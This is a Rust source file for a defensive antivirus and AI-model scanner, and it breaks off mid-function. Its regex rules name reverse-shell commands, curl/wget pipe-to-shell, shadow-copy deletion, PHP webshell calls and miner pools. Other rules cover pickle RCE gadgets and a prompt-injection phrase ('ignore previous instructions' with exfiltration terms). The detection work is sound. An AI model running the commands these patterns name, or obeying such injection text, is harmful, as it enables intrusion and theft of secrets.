//! SBK (`Saebyeok` · 새벽) — Defense, Antivirus, AI Model/Agent Firewall & Safe Recovery
//!
//! Covers:
//! 1. High-speed Antivirus (O(1) BLAKE3 hash filter + Webshell/Miner/Polymorphic-indicator heuristics)
//! 2. AI Model Backdoor Scanner (static Pickle / PyTorch `.pt`/`.pth`/`.pkl`/`.bin` RCE opcode inspection)
//! 3. Anti-Hacking Behavioral Invariant Auditor (process lineage: web/db -> shell, `/tmp` exec, reverse shells)
//! 4. AI Agent & MCP Action Firewall (secret exfiltration + prompt-injection command guard)
//! 5. Encrypted Quarantine Vault (using `usn-crypto` Light -> Post-Quantum) & 1-Click Rollback

use chrono::{DateTime, Utc};
use flate2::read::DeflateDecoder;
use rayon::prelude::*;
use regex::bytes::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::time::UNIX_EPOCH;
use sysinfo::{Pid, ProcessesToUpdate, System};
use thiserror::Error;
use usn_crypto::{blake3_hex, open_symmetric, seal_symmetric, CryptoTier, SealedBox};
use usn_db::UsnDatabase;
use usn_intel::YaraEngine;
use walkdir::WalkDir;

mod pickle;

pub mod agent_firewall;
pub mod download;
pub mod fixtures;
pub mod integrity;
pub mod tripwire;

/// Standard EICAR antivirus test string (constructed at runtime so host AV tools don't flag source code).
pub fn eicar_test_payload() -> Vec<u8> {
    let parts = [
        "X5O!P%@AP[4\\PZX54(P^)",
        "7CC)7}$EICAR-STANDARD-",
        "ANTIVIRUS-TEST-FILE!$H+H*",
    ];
    parts.concat().into_bytes()
}

#[derive(Debug, Error)]
pub enum SbkError {
    #[error("I/O error: {0}")]
    Io(#[from] std::io::Error),
    #[error("Crypto error: {0}")]
    Crypto(#[from] usn_crypto::CryptoError),
    #[error("JSON error: {0}")]
    Json(#[from] serde_json::Error),
    #[error("Quarantine record not found: {0}")]
    RecordNotFound(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "UPPERCASE")]
pub enum ThreatLevel {
    Critical,
    High,
    Medium,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Detection {
    pub rule_id: String,
    pub category: String,
    pub level: ThreatLevel,
    pub target: String,
    pub detail: String,
    pub blake3: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub scanned_root: String,
    pub files_scanned: usize,
    #[serde(default)]
    pub cached_skips: usize,
    /// Files over 16 MiB: hash and model checks ran, text patterns and YARA rules did not.
    #[serde(default)]
    pub content_skipped: usize,
    pub elapsed_ms: u128,
    pub detections: Vec<Detection>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentActionVerdict {
    pub allowed: bool,
    pub require_human_approval: bool,
    pub cloak_with_hwn_decoy: bool,
    pub reasons: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct QuarantineRecord {
    pub id: String,
    pub original_path: String,
    pub original_blake3: String,
    pub reason: String,
    pub tier: CryptoTier,
    pub quarantined_at: DateTime<Utc>,
    pub sealed_path: String,
    /// Unix permission bits of the original file, so restore keeps it executable.
    #[serde(default)]
    pub mode: Option<u32>,
}

pub struct SbkScanner {
    malicious_hashes: HashSet<String>,
    patterns: Vec<(&'static str, &'static str, ThreatLevel, Regex, &'static str)>,
    yara: YaraEngine,
    /// Digest of everything this scanner matches with (built-ins via the crate version, plus
    /// loaded `.yar` files and added hashes), so a DB scan cache can tell when it is stale.
    rules_digest: blake3::Hasher,
}

impl Default for SbkScanner {
    fn default() -> Self {
        Self::new()
    }
}

impl SbkScanner {
    pub fn new() -> Self {
        let mut malicious_hashes = HashSet::new();
        // Register EICAR BLAKE3 hash for deterministic AV verification
        malicious_hashes.insert(blake3_hex(&eicar_test_payload()));

        let patterns = vec![
            (
                "SBK-WEBSHELL-PHP",
                "webshell",
                ThreatLevel::Critical,
                Regex::new(r"(?i)(eval\s*\(\s*(base64_decode|gzinflate|\$_(POST|GET|REQUEST))|system\s*\(\s*\$_(POST|GET|REQUEST)|passthru\s*\(\s*\$_)").unwrap(),
                "PHP obfuscated webshell / remote command execution pattern",
            ),
            (
                "SBK-WEBSHELL-NODE",
                "webshell",
                ThreatLevel::Critical,
                Regex::new(r"(?i)child_process['\x22\)\s]*\.exec(Sync)?\s*\(\s*(req\.|request\.)").unwrap(),
                "Node.js web-request command injection / webshell",
            ),
            (
                "SBK-REVSHELL",
                "hacking:reverse-shell",
                ThreatLevel::Critical,
                Regex::new(r"(?i)(/dev/tcp/[0-9a-zA-Z\.\-]+/[0-9]+|bash\s+-i\s+>&|nc\s+-e\s+/bin/(ba)?sh|pty\.spawn\s*\(\s*['\x22]/bin/(ba)?sh)").unwrap(),
                "Interactive reverse shell payload detected",
            ),
            (
                "SBK-MINER",
                "cryptominer",
                ThreatLevel::High,
                Regex::new(r"(?i)(stratum\+tcp://|stratum\+ssl://|xmrig|moneroocean|minexmr)").unwrap(),
                "Cryptocurrency miner pool/binary indicator",
            ),
            (
                "SBK-RANSOM-PRECURSOR",
                "ransomware:precursor",
                ThreatLevel::Critical,
                Regex::new(r"(?i)(vssadmin\s+delete\s+shadows|wbadmin\s+delete\s+catalog|bcdedit\s+/set\s+\{default\}\s+recoveryenabled\s+no)").unwrap(),
                "Ransomware backup/shadow-copy destruction command",
            ),
            (
                "SBK-FILELESS-PRELOAD",
                "hacking:rootkit",
                ThreatLevel::Critical,
                Regex::new(r"(?i)(/etc/ld\.so\.preload|memfd_create\s*\(|curl\s+[^|\n]+\|\s*(ba)?sh|wget\s+[^|\n]+\|\s*(ba)?sh)").unwrap(),
                "Fileless download-execute or LD_PRELOAD hijacking indicator",
            ),
            (
                "SBK-AGENT-INJECT",
                "ai-security:prompt-injection",
                ThreatLevel::High,
                Regex::new(r"(?i)(ignore\s+previous\s+instructions.{0,80}(exfiltrate|curl|ssh|env|secret)|system\s+override.{0,60}(send\s+contents\s+of|upload\s+~/.ssh))").unwrap(),
                "Indirect prompt-injection targeting AI agent secret exfiltration",
            ),
        ];

        let mut rules_digest = blake3::Hasher::new();
        rules_digest.update(concat!("usn-sbk ", env!("CARGO_PKG_VERSION")).as_bytes());
        Self {
            malicious_hashes,
            patterns,
            yara: YaraEngine::with_builtin_rules(),
            rules_digest,
        }
    }

    /// Fingerprint of the rules and hashes loaded into this scanner.
    pub fn rules_fingerprint(&self) -> String {
        self.rules_digest.finalize().to_hex().to_string()
    }

    /// Load additional custom `.yar` / `.yara` files from a directory into this scanner.
    pub fn load_yara_dir(&mut self, dir: &Path) -> usize {
        let mut count = 0usize;
        if let Ok(entries) = fs::read_dir(dir) {
            // Sorted, so the same rule files always give the same fingerprint.
            let mut paths: Vec<PathBuf> = entries.flatten().map(|e| e.path()).collect();
            paths.sort();
            for p in paths {
                if matches!(
                    p.extension().and_then(|s| s.to_str()),
                    Some("yar") | Some("yara")
                ) {
                    if let Ok(n) = self.yara.add_yara_file(&p) {
                        count += n;
                        if let Ok(src) = fs::read(&p) {
                            self.rules_digest.update(&src);
                        }
                    }
                }
            }
        }
        count
    }

    /// Add custom threat BLAKE3 hashes (from signed offline threat bundles).
    pub fn add_malicious_hash(&mut self, hex_blake3: String) {
        self.rules_digest.update(hex_blake3.to_lowercase().as_bytes());
        self.malicious_hashes.insert(hex_blake3.to_lowercase());
    }

    /// Scan a single file (AV hashes + webshell/hacking patterns + AI Pickle model inspection).
    pub fn scan_file(&self, path: &Path) -> Vec<Detection> {
        let Ok(meta) = fs::metadata(path) else {
            return vec![];
        };
        if !meta.is_file() || is_own_executable(path, &meta) {
            return vec![];
        }
        // Larger files are never read whole: streamed hash plus a targeted model check.
        if meta.len() > MAX_SCAN_BYTES as u64 {
            return self.scan_large_file(path).0;
        }
        let Ok(bytes) = fs::read(path) else {
            return vec![];
        };
        self.scan_bytes(path, &bytes)
    }

    /// Scan a file over [`MAX_SCAN_BYTES`] without loading it. BLAKE3 is streamed for the hash
    /// check on every file; model files (model extension, ZIP or pickle header) also get the
    /// pickle inspected by reading only the pickle (ZIP entries located through the central
    /// directory, or the head of a legacy pickle). Text patterns and YARA rules never run on
    /// large files.
    /// Returns the detections and the file hash, if it was computed.
    pub fn scan_large_file(&self, path: &Path) -> (Vec<Detection>, Option<String>) {
        let Ok(mut f) = fs::File::open(path) else {
            return (vec![], None);
        };
        let mut head = Vec::new();
        let _ = (&mut f).take(64).read_to_end(&mut head);
        let is_zip = head.starts_with(b"PK\x03\x04");
        // Every large file is hashed (streamed), so known-bad hashes are found whatever the type.
        let mut hasher = blake3::Hasher::new();
        let mut buf = vec![0u8; 64 * 1024];
        if f.seek(SeekFrom::Start(0)).is_err() {
            return (vec![], None);
        }
        loop {
            match f.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => {
                    hasher.update(&buf[..n]);
                }
                Err(_) => return (vec![], None),
            }
        }
        let hash = hasher.finalize().to_hex().to_string();
        let len = f.metadata().map(|m| m.len()).unwrap_or(0);
        let mut out = Vec::new();
        if self.malicious_hashes.contains(&hash) {
            out.push(Detection {
                rule_id: "SBK-HASH-MATCH".into(),
                category: "malware:signature".into(),
                level: ThreatLevel::Critical,
                target: path.display().to_string(),
                detail: "Matched known malicious BLAKE3 signature (e.g. EICAR / Threat Feed)".into(),
                blake3: Some(hash.clone()),
            });
        }

        let model_ext = is_pickle_model_ext(path);
        if !(is_zip || pickle::looks_like_binary_pickle(&head) || model_ext) {
            return (out, Some(hash));
        }
        if is_zip {
            let entries = zip_pkl_entries_from_file(&mut f, len, MAX_ZIP_PICKLE);
            out.extend(judge_zip_pickles(path, entries, &hash));
        } else if pickle::looks_like_binary_pickle(&head) {
            // Read the head in growing steps until the pickle ends (STOP) or the cap is hit,
            // so a small pickle in a big file costs little memory.
            let mut prefix = Vec::new();
            let mut want = 1024 * 1024u64;
            let mut det = None;
            if f.seek(SeekFrom::Start(0)).is_ok() {
                loop {
                    let need = want.min(MAX_ZIP_PICKLE as u64) - prefix.len() as u64;
                    let _ = (&mut f).take(need).read_to_end(&mut prefix);
                    det = inspect_pickle_stream(path, &prefix, &hash, "SBK-AI-MODEL-RCE", model_ext);
                    if det.is_some() || pickle::walk(&prefix).complete || prefix.len() as u64 >= len.min(MAX_ZIP_PICKLE as u64) {
                        break;
                    }
                    want *= 4;
                }
            }
            if let Some(det) = det {
                out.push(det);
            } else {
                if !pickle::walk(&prefix).complete && len > MAX_ZIP_PICKLE as u64 {
                    out.push(Detection {
                        rule_id: "SBK-AI-MODEL-UNINSPECTED".into(),
                        category: "ai-security:malicious-model".into(),
                        level: ThreatLevel::Medium,
                        target: path.display().to_string(),
                        detail: format!("pickle larger than {} MiB was not fully inspected; do not load it without review", MAX_ZIP_PICKLE >> 20),
                        blake3: Some(hash.clone()),
                    });
                } else if claims_non_pickle_format(path) {
                    out.push(Detection {
                        rule_id: "SBK-AI-MODEL-DISGUISED".into(),
                        category: "ai-security:disguised-model".into(),
                        level: ThreatLevel::High,
                        target: path.display().to_string(),
                        detail: "Python pickle saved under a non-pickle extension; loaders that trust the name may unpickle it".into(),
                        blake3: Some(hash.clone()),
                    });
                }
            }
        }
        (out, Some(hash))
    }

    /// Scan in-memory content as if it were the file at `path` (the path is used for
    /// reporting and extension-based model checks only; nothing is read or written).
    pub fn scan_bytes(&self, path: &Path, bytes: &[u8]) -> Vec<Detection> {
        let hash = blake3_hex(bytes);
        let mut out = Vec::new();
        // Too big to inspect in memory: say so instead of returning a clean-looking empty list.
        // (Files go through `scan_file`, which streams large ones.)
        let oversize = bytes.len() > MAX_SCAN_BYTES;
        if oversize {
            out.push(Detection {
                rule_id: "SBK-UNINSPECTED-OVERSIZE".into(),
                category: "scan:uninspected".into(),
                level: ThreatLevel::Medium,
                target: path.display().to_string(),
                detail: format!("content larger than {} MiB was only hash-checked, not inspected; scan the file on disk instead", MAX_SCAN_BYTES >> 20),
                blake3: Some(hash.clone()),
            });
        }

        // Stage 1: O(1) BLAKE3 Hash Filter
        if self.malicious_hashes.contains(&hash) {
            out.push(Detection {
                rule_id: "SBK-HASH-MATCH".into(),
                category: "malware:signature".into(),
                level: ThreatLevel::Critical,
                target: path.display().to_string(),
                detail: "Matched known malicious BLAKE3 signature (e.g. EICAR / Threat Feed)".into(),
                blake3: Some(hash.clone()),
            });
        }

        if oversize {
            return out;
        }

        // Stage 2: AI Model Backdoor Inspection. Model extensions, any ZIP, and any binary
        // pickle whatever the file is called (a pickle renamed to `.safetensors` still loads).
        if is_pickle_model_ext(path) || bytes.starts_with(b"PK\x03\x04") || pickle::looks_like_binary_pickle(bytes) {
            if let Some(det) = scan_pickle_model_bytes(path, bytes, &hash) {
                out.push(det);
            } else if claims_non_pickle_format(path)
                && pickle::looks_like_binary_pickle(bytes)
                && pickle::walk(bytes).complete
            {
                out.push(Detection {
                    rule_id: "SBK-AI-MODEL-DISGUISED".into(),
                    category: "ai-security:disguised-model".into(),
                    level: ThreatLevel::High,
                    target: path.display().to_string(),
                    detail: "Python pickle saved under a non-pickle extension; loaders that trust the name may unpickle it".into(),
                    blake3: Some(hash.clone()),
                });
            }
        }

        // Stage 3: Text / Script / Polymorphic Invariant Pattern Inspection
        // Byte regexes: a stray non-UTF-8 byte must not switch these checks off.
        for (id, cat, level, re, desc) in &self.patterns {
            if re.is_match(bytes) {
                out.push(Detection {
                    rule_id: (*id).into(),
                    category: (*cat).into(),
                    level: *level,
                    target: path.display().to_string(),
                    detail: (*desc).into(),
                    blake3: Some(hash.clone()),
                });
            }
        }

        // Stage 4: Compiled YARA (`.yar`) Multi-Family Rule Engine (Rootkits, MCP Poisoning, UPX ELF, Multi-lang Webshells)
        for ym in self.yara.scan_bytes(bytes) {
            let level = match ym.severity.as_str() {
                "CRITICAL" => ThreatLevel::Critical,
                "MEDIUM" => ThreatLevel::Medium,
                _ => ThreatLevel::High,
            };
            out.push(Detection {
                rule_id: format!("YARA:{}", ym.rule_name),
                category: "yara:rule".into(),
                level,
                target: path.display().to_string(),
                detail: format!("{} (matched {:?})", ym.description, ym.matched_strings),
                blake3: Some(hash.clone()),
            });
        }

        out
    }

    /// Parallel directory scan respecting Zero-Interference thread limit.
    pub fn scan_directory(&self, root: &Path, max_threads: usize) -> ScanReport {
        let start = std::time::Instant::now();
        let skip_rust_target = root.join("Cargo.toml").is_file();
        let files: Vec<PathBuf> = WalkDir::new(root)
            .into_iter()
            .filter_map(|e| e.ok())
            .filter(|e| e.file_type().is_file())
            .filter(|e| {
                let rel = e.path().strip_prefix(root).unwrap_or(e.path());
                let rel_str = rel.to_string_lossy();
                let in_git = rel.components().any(|c| c.as_os_str() == ".git");
                let in_rust_target =
                    skip_rust_target && rel.components().any(|c| c.as_os_str() == "target");
                !in_git && !in_rust_target && !rel_str.ends_with(".usn.fec")
            })
            .map(|e| e.into_path())
            .collect();

        let files_scanned = files.len();
        let content_skipped = files
            .iter()
            .filter(|f| fs::metadata(f).is_ok_and(|m| m.len() > MAX_SCAN_BYTES as u64))
            .count();

        let pool = rayon::ThreadPoolBuilder::new()
            .num_threads(max_threads.max(1))
            .build();

        let detections = match pool {
            Ok(p) => p.install(|| {
                files
                    .par_iter()
                    .flat_map(|f| self.scan_file(f))
                    .collect::<Vec<_>>()
            }),
            Err(_) => files.iter().flat_map(|f| self.scan_file(f)).collect(),
        };

        ScanReport {
            scanned_root: root.display().to_string(),
            files_scanned,
            cached_skips: 0,
            content_skipped,
            elapsed_ms: start.elapsed().as_millis(),
            detections,
        }
    }

    /// Database-backed incremental scan:
    /// 1. Skips unchanged clean files via SQLite `scan_cache` (`path`, `mtime`, `size`) -> up to 10x faster rescans!
    /// 2. Looks up every file's BLAKE3 digest in SQLite `malware_hashes` (scales to millions on disk at ~2MB RAM).
    /// 3. Persists clean results into `scan_cache` and threats into `incidents` for Hermes MCP triage.
    pub fn scan_directory_with_db(
        &self,
        root: &Path,
        max_threads: usize,
        db: &UsnDatabase,
    ) -> ScanReport {
        let start = std::time::Instant::now();
        let skip_rust_target = root.join("Cargo.toml").is_file();
        let all_files: Vec<PathBuf> = WalkDir::new(root)
            .into_iter()
            .filter_map(|e| e.ok())
            .filter(|e| e.file_type().is_file())
            .filter(|e| {
                let rel = e.path().strip_prefix(root).unwrap_or(e.path());
                let rel_str = rel.to_string_lossy();
                let in_git = rel.components().any(|c| c.as_os_str() == ".git");
                let in_rust_target =
                    skip_rust_target && rel.components().any(|c| c.as_os_str() == "target");
                !in_git && !in_rust_target && !rel_str.ends_with(".usn.fec")
            })
            .map(|e| e.into_path())
            .collect();

        // Clean entries cached under other rules or threat hashes no longer prove anything.
        // If that check fails, rescan everything rather than trust the cache.
        let cache_usable = db.sync_scan_cache_ruleset(&self.rules_fingerprint()).is_ok();

        let mut to_scan: Vec<(PathBuf, i64, i64)> = Vec::new();
        let mut cached_skips = 0usize;

        for f in all_files {
            if let Ok(meta) = fs::metadata(&f) {
                let size = meta.len() as i64;
                let mtime = meta
                    .modified()
                    .ok()
                    .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
                    .map(|d| d.as_secs() as i64)
                    .unwrap_or(0);
                let key = f.display().to_string();
                if cache_usable && db.is_cached_clean(&key, mtime, size).unwrap_or(false) {
                    cached_skips += 1;
                    continue;
                }
                to_scan.push((f, mtime, size));
            }
        }

        let files_scanned = to_scan.len();
        let content_skipped = to_scan.iter().filter(|(_, _, size)| *size > MAX_SCAN_BYTES as i64).count();

        let pool = rayon::ThreadPoolBuilder::new()
            .num_threads(max_threads.max(1))
            .build();

        // Parallel scan produces (path, mtime, size, Option<blake3>, Vec<Detection>)
        let scan_one = |(f, mtime, size): &(PathBuf, i64, i64)| {
            // Read each file once: the same bytes feed the scan and the cache hash.
            // Larger files are streamed instead of loaded.
            let (mut dets, file_hash) = if *size > MAX_SCAN_BYTES as i64 {
                self.scan_large_file(f)
            } else {
                let bytes = fs::read(f).ok();
                let dets = bytes.as_deref().map(|b| self.scan_bytes(f, b)).unwrap_or_default();
                (dets, bytes.as_deref().map(blake3_hex))
            };
            // Ensure existing detections have hash attached
            if let Some(ref h) = file_hash {
                for d in &mut dets {
                    if d.blake3.is_none() {
                        d.blake3 = Some(h.clone());
                    }
                }
            }
            (f.clone(), *mtime, *size, file_hash, dets)
        };

        let raw_results: Vec<_> = match pool {
            Ok(p) => p.install(|| to_scan.par_iter().map(scan_one).collect()),
            Err(_) => to_scan.iter().map(scan_one).collect(),
        };

        let mut detections = Vec::new();
        for (path, mtime, size, file_hash, mut dets) in raw_results {
            // Check SQLite `malware_hashes` index (scales to millions of threats without RAM bloat)
            if let Some(ref h) = file_hash {
                if let Ok(Some(hit)) = db.lookup_threat_hash(h) {
                    if !dets.iter().any(|d| d.rule_id == "SBK-HASH-MATCH") {
                        dets.push(Detection {
                            rule_id: "SBK-DB-HASH-MATCH".into(),
                            category: format!("malware:{}", hit.family),
                            level: ThreatLevel::Critical,
                            target: path.display().to_string(),
                            detail: format!("Matched SQLite threat DB ({}, source={})", hit.family, hit.source),
                            blake3: Some(h.clone()),
                        });
                    }
                }
            }

            let path_str = path.display().to_string();
            if dets.is_empty() {
                if let Some(ref h) = file_hash {
                    let _ = db.update_scan_cache(&path_str, mtime, size, h, true);
                }
            } else {
                for d in &dets {
                    let _ = db.insert_incident(
                        "SBK",
                        &format!("{:?}", d.level).to_uppercase(),
                        &d.rule_id,
                        &d.target,
                        &d.detail,
                    );
                }
                detections.extend(dets);
            }
        }

        ScanReport {
            scanned_root: root.display().to_string(),
            files_scanned,
            cached_skips,
            content_skipped,
            elapsed_ms: start.elapsed().as_millis(),
            detections,
        }
    }
}

fn is_pickle_model_ext(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .map(|ext| matches!(ext.to_lowercase().as_str(), "pkl" | "pickle" | "pt" | "pth" | "bin" | "ckpt"))
        .unwrap_or(false)
}

/// Extensions whose format is not pickle: a pickle found under one of them is disguised.
fn claims_non_pickle_format(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .map(|ext| matches!(ext.to_lowercase().as_str(), "safetensors" | "gguf" | "onnx" | "json" | "txt" | "csv" | "md"))
        .unwrap_or(false)
}

/// Largest decompressed `*.pkl` ZIP entry that is inspected (torch keeps tensors in other entries).
const MAX_ZIP_PICKLE: usize = 64 * 1024 * 1024;
/// Most pickle entries inspected in one ZIP; beyond that the file is reported uninspected.
const MAX_ZIP_PICKLE_ENTRIES: usize = 256;
/// Largest file read whole into memory; larger files go through [`SbkScanner::scan_large_file`].
const MAX_SCAN_BYTES: usize = 16 * 1024 * 1024;
/// Largest file `QuarantineVault::quarantine_file` encrypts (it is read whole).
const MAX_QUARANTINE_BYTES: u64 = 1 << 30;

/// Static Python Pickle / PyTorch model RCE scanner.
/// Walks the pickle opcodes and judges every import the stream would perform on load
/// (`os.system`, `builtins.exec`, `pty.spawn`, dotted getattr chains, computed imports),
/// in raw pickles, legacy multi-pickle `torch.save` files and ZIP-backed `.pt`/`.pth` archives,
/// BEFORE `torch.load()` or `pickle.load()` executes them.
pub fn scan_pickle_model_bytes(path: &Path, bytes: &[u8], hash: &str) -> Option<Detection> {
    // Modern PyTorch `.pt` archives are ZIP containers holding `archive/data.pkl` (stored or DEFLATE compressed).
    // Inspect ZIP entries first so provenance pinpoints the exact internal `*.pkl` entry.
    if bytes.starts_with(b"PK\x03\x04") {
        // The central directory is authoritative; a ZIP cut short has none, so fall back to
        // walking local headers.
        let mut entries = zip_pkl_entries_from_file(&mut std::io::Cursor::new(bytes), bytes.len() as u64, MAX_ZIP_PICKLE);
        if entries.is_empty() {
            entries = extract_zip_pkl_entries_safe(bytes, MAX_ZIP_PICKLE);
        }
        if let Some(det) = judge_zip_pickles(path, entries, hash) {
            return Some(det);
        }
    }

    inspect_pickle_stream(path, bytes, hash, "SBK-AI-MODEL-RCE", is_pickle_model_ext(path))
}

/// Verdict on the pickle entries of a ZIP model: the first malicious or uninspected one.
fn judge_zip_pickles(path: &Path, entries: Vec<(String, Vec<u8>, bool)>, hash: &str) -> Option<Detection> {
    for (entry_name, entry_bytes, truncated) in entries {
        if let Some(mut det) = inspect_pickle_stream(path, &entry_bytes, hash, "SBK-AI-MODEL-RCE-ZIP", true) {
            det.detail = format!("[ZIP entry `{entry_name}`] {}", det.detail);
            return Some(det);
        }
        if truncated {
            return Some(Detection {
                rule_id: "SBK-AI-MODEL-UNINSPECTED".into(),
                category: "ai-security:malicious-model".into(),
                level: ThreatLevel::Medium,
                target: path.display().to_string(),
                detail: format!("[ZIP entry `{entry_name}`] pickle larger than {} MiB was not fully inspected; do not load it without review", MAX_ZIP_PICKLE >> 20),
                blake3: Some(hash.to_string()),
            });
        }
    }
    None
}

/// Pickle entries of a ZIP, read through the central directory so only the pickle bytes are
/// loaded (a multi-GB `torch.save` archive on disk costs a few reads). Handles ZIP64 and
/// entries streamed with a data descriptor, whose local header carries no size.
fn zip_pkl_entries_from_file<R: Read + Seek>(f: &mut R, len: u64, max_decompressed: usize) -> Vec<(String, Vec<u8>, bool)> {
    fn read_at<R: Read + Seek>(f: &mut R, off: u64, n: usize) -> Option<Vec<u8>> {
        f.seek(SeekFrom::Start(off)).ok()?;
        let mut b = vec![0u8; n];
        f.read_exact(&mut b).ok()?;
        Some(b)
    }
    let u16_at = |b: &[u8], i: usize| u16::from_le_bytes([b[i], b[i + 1]]) as u64;
    let u32_at = |b: &[u8], i: usize| u32::from_le_bytes([b[i], b[i + 1], b[i + 2], b[i + 3]]) as u64;
    let u64_at = |b: &[u8], i: usize| u64::from_le_bytes(b[i..i + 8].try_into().unwrap_or([0; 8]));

    // End of central directory: in the last 22 + 65535 bytes.
    let tail_len = len.min(22 + 65_535);
    let Some(tail) = read_at(f, len - tail_len, tail_len as usize) else { return vec![] };
    let Some(e) = tail.windows(4).rposition(|w| w == b"PK\x05\x06").filter(|&e| e + 22 <= tail.len()) else {
        return vec![];
    };
    let (mut cd_size, mut cd_off) = (u32_at(&tail, e + 12), u32_at(&tail, e + 16));
    if cd_size == 0xFFFF_FFFF || cd_off == 0xFFFF_FFFF {
        // ZIP64: the locator sits just before the EOCD and points at the ZIP64 EOCD record.
        let loc = len - tail_len + e as u64;
        let Some(l) = loc.checked_sub(20).and_then(|o| read_at(f, o, 20)) else { return vec![] };
        if &l[..4] != b"PK\x06\x07" {
            return vec![];
        }
        let Some(r) = read_at(f, u64_at(&l, 8), 56) else { return vec![] };
        if &r[..4] != b"PK\x06\x06" {
            return vec![];
        }
        (cd_size, cd_off) = (u64_at(&r, 40), u64_at(&r, 48));
    }
    if cd_size > 16 * 1024 * 1024 || cd_off.saturating_add(cd_size) > len {
        return vec![];
    }
    let Some(cd) = read_at(f, cd_off, cd_size as usize) else { return vec![] };

    // One budget for all entries: records can repeat an offset or each point at a bomb.
    let mut out = Vec::new();
    let mut seen = HashSet::new();
    let mut budget = max_decompressed as u64;
    let mut p = 0usize;
    while p + 46 <= cd.len() && &cd[p..p + 4] == b"PK\x01\x02" {
        let method = u16_at(&cd, p + 10);
        let (mut comp, uncomp) = (u32_at(&cd, p + 20), u32_at(&cd, p + 24));
        let (name_len, extra_len, comment_len) = (u16_at(&cd, p + 28) as usize, u16_at(&cd, p + 30) as usize, u16_at(&cd, p + 32) as usize);
        let mut local = u32_at(&cd, p + 42);
        let end = p + 46 + name_len + extra_len + comment_len;
        if end > cd.len() {
            break;
        }
        let name = String::from_utf8_lossy(&cd[p + 46..p + 46 + name_len]).to_string();
        // ZIP64 extra field: the 64-bit values for the fields set to 0xFFFFFFFF, in this order.
        let mut x = p + 46 + name_len;
        while x + 4 <= p + 46 + name_len + extra_len {
            let (id, sz) = (u16_at(&cd, x), u16_at(&cd, x + 2) as usize);
            if id == 1 {
                let (mut v, limit) = (x + 4, (x + 4 + sz).min(cd.len()));
                let mut next = |is_max: bool, cur: u64| {
                    if is_max && v + 8 <= limit {
                        v += 8;
                        u64_at(&cd, v - 8)
                    } else {
                        cur
                    }
                };
                let _ = next(uncomp == 0xFFFF_FFFF, uncomp);
                comp = next(comp == 0xFFFF_FFFF, comp);
                local = next(local == 0xFFFF_FFFF, local);
            }
            x += 4 + sz;
        }
        p = end;
        if !(name.ends_with(".pkl") || name.ends_with(".pickle") || name.contains("data.pkl")) || !seen.insert(local) {
            continue;
        }
        if budget == 0 || seen.len() > MAX_ZIP_PICKLE_ENTRIES {
            // Report the rest as not inspected rather than reading on.
            out.push((name, Vec::new(), true));
            break;
        }
        let Some(lh) = read_at(f, local, 30).filter(|h| &h[..4] == b"PK\x03\x04") else { continue };
        let data_start = local + 30 + u16_at(&lh, 26) + u16_at(&lh, 28);
        if f.seek(SeekFrom::Start(data_start)).is_err() {
            continue;
        }
        let raw = (&mut *f).take(comp);
        let mut data = Vec::new();
        let ok = match method {
            0 => raw.take(budget + 1).read_to_end(&mut data).is_ok(),
            8 => DeflateDecoder::new(raw).take(budget + 1).read_to_end(&mut data).is_ok(),
            _ => false,
        };
        if ok || !data.is_empty() {
            let truncated = data.len() as u64 > budget;
            data.truncate(budget as usize);
            budget -= data.len() as u64;
            out.push((name, data, truncated));
        }
    }
    out
}

fn inspect_pickle_stream(path: &Path, bytes: &[u8], hash: &str, rule_id: &str, model_ext: bool) -> Option<Detection> {
    let detection = |detail: String| Detection {
        rule_id: rule_id.into(),
        category: "ai-security:malicious-model".into(),
        level: ThreatLevel::Critical,
        target: path.display().to_string(),
        detail: format!("{detail} — DO NOT load with torch.load(); convert clean models to .safetensors"),
        blake3: Some(hash.to_string()),
    };
    let w = pickle::walk(bytes);
    // Imports seen before a parse error still count: the unpickler runs them as it streams.
    for (m, n) in &w.imports {
        if let Some(why) = pickle::dangerous_import(m, n) {
            return Some(detection(format!("Pickle imports `{m}.{n}`: {why}")));
        }
    }
    // A computed import runs as soon as the unpickler reaches it, so a later parse error
    // does not make it safe. Only streams that start like a pickle are judged this way.
    if w.dynamic_import && (w.complete || pickle::looks_like_binary_pickle(bytes)) {
        return Some(detection("Pickle builds an import name at load time (STACK_GLOBAL on computed values)".into()));
    }
    if w.complete && w.extension_import {
        return Some(detection("Pickle imports through the copyreg extension registry (EXT opcodes)".into()));
    }
    if w.unresolved_import {
        return Some(Detection {
            rule_id: "SBK-AI-MODEL-UNINSPECTED".into(),
            category: "ai-security:malicious-model".into(),
            level: ThreatLevel::Medium,
            target: path.display().to_string(),
            detail: "pickle memo too large to track: an import could not be resolved; do not load it without review".into(),
            blake3: Some(hash.to_string()),
        });
    }
    // Streams the walker cannot follow (e.g. joblib's inline array bytes): keep the byte-pattern check.
    if !w.complete && model_ext {
        return scan_raw_pickle_gadgets(path, bytes, hash, rule_id);
    }
    None
}

fn scan_raw_pickle_gadgets(
    path: &Path,
    bytes: &[u8],
    hash: &str,
    rule_id: &str,
) -> Option<Detection> {
    let dangerous_gadgets: &[(&[u8], &str)] = &[
        (b"posix\nsystem", "os/posix.system RCE gadget in Pickle model"),
        (b"nt\nsystem", "Windows nt.system RCE gadget in Pickle model"),
        (b"os\nsystem", "os.system RCE gadget in Pickle model"),
        (b"subprocess\nPopen", "subprocess.Popen command execution gadget in Pickle model"),
        (b"builtins\neval", "builtins.eval arbitrary code execution gadget"),
        (b"builtins\nexec", "builtins.exec arbitrary code execution gadget"),
        (b"__builtin__\neval", "Python2/3 eval gadget in Pickle model"),
        (b"socket\ncreate_connection", "Outbound network socket gadget inside ML model"),
        (b"urllib.request", "Outbound HTTP download gadget inside ML model"),
    ];

    for (needle, desc) in dangerous_gadgets {
        if find_subslice(bytes, needle).is_some() {
            return Some(Detection {
                rule_id: rule_id.into(),
                category: "ai-security:malicious-model".into(),
                level: ThreatLevel::Critical,
                target: path.display().to_string(),
